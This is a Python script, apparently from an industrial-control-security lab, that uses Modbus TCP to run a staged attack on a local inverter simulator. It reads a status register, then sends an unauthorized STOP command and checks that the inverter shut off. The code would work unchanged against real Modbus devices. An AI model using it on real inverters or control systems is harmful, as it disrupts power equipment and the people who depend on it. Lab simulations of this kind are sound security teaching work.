import time
from pymodbus.client import ModbusTcpClient

# Configuration matching the inverter simulator
INVERTER_IP = "127.0.0.1"
INVERTER_PORT = 502
UNIT_ID = 1

# Key register addresses from the project's documentation
STATUS_REGISTER = 5
CONTROL_COMMAND_REGISTER = 7

# Commands and Status enums
STOP_COMMAND = 0
STATUS_MAP = {0: "OFF", 1: "STARTING", 2: "RUNNING", 3: "FAULT"}

def simulate_attack():
    """
    Simulates an attack by connecting to the inverter, reading its status,
    and sending a disruptive command if it's running.
    """
    client = ModbusTcpClient(INVERTER_IP, port=INVERTER_PORT)
    try:
        print(f"Connecting to inverter at {INVERTER_IP}:{INVERTER_PORT} to simulate attack...")
        client.connect()

        # --- Phase 1: Reconnaissance ---
        print("\n[ATTACK PHASE 1: RECONNAISSANCE]")
        print(f"Reading status from register {STATUS_REGISTER}...")
        # Passing UNIT_ID as a positional argument
        read_request = client.read_holding_registers(STATUS_REGISTER, 1, UNIT_ID)

        if read_request.isError():
            print("Reconnaissance failed: Could not read status.")
            print("Is the inverter.py script running? Please start it in another terminal.")
            return

        initial_status = read_request.registers[0]
        print(f"Success. Current inverter status is: {initial_status} ({STATUS_MAP.get(initial_status, 'UNKNOWN')})")

        # --- Phase 2: Disruption ---
        if initial_status in [1, 2]:  # If status is STARTING or RUNNING
            print("\n[ATTACK PHASE 2: DISRUPTION]")
            print("Inverter is active. Sending unauthorized STOP command...")
            # Passing UNIT_ID as a positional argument
            write_request = client.write_register(CONTROL_COMMAND_REGISTER, STOP_COMMAND, UNIT_ID)

            if write_request.isError():
                print("Disruption failed: Could not send STOP command.")
            else:
                print("Disruptive command sent successfully.")

                # --- Phase 3: Verification ---
                print("\n[ATTACK PHASE 3: VERIFICATION]")
                print("Waiting a moment for state to update...")
                time.sleep(1)
                # Passing UNIT_ID as a positional argument
                verify_request = client.read_holding_registers(STATUS_REGISTER, 1, UNIT_ID)
                if not verify_request.isError():
                    final_status = verify_request.registers[0]
                    print(f"Verification successful. New status is: {final_status} ({STATUS_MAP.get(final_status, 'UNKNOWN')})")
                    if final_status == 0:
                        print("\n>>> ATTACK SUCCESSFUL: The inverter was forced to STOP.")
                    else:
                        print("\n>>> ATTACK PARTIALLY SUCCESSFUL: The state changed, but not to OFF.")
                else:
                    print("Verification failed: Could not read status after attack.")
        else:
            print("\nInverter is already OFF. The reconnaissance was successful, but no disruptive action was taken.")

    except Exception as e:
        print(f"\nAn error occurred: {e}")
        print("Please ensure the inverter.py server is running and accessible.")

    finally:
        if client.is_socket_open():
            client.close()
            print("\nConnection closed.")

if __name__ == "__main__":
    simulate_attack()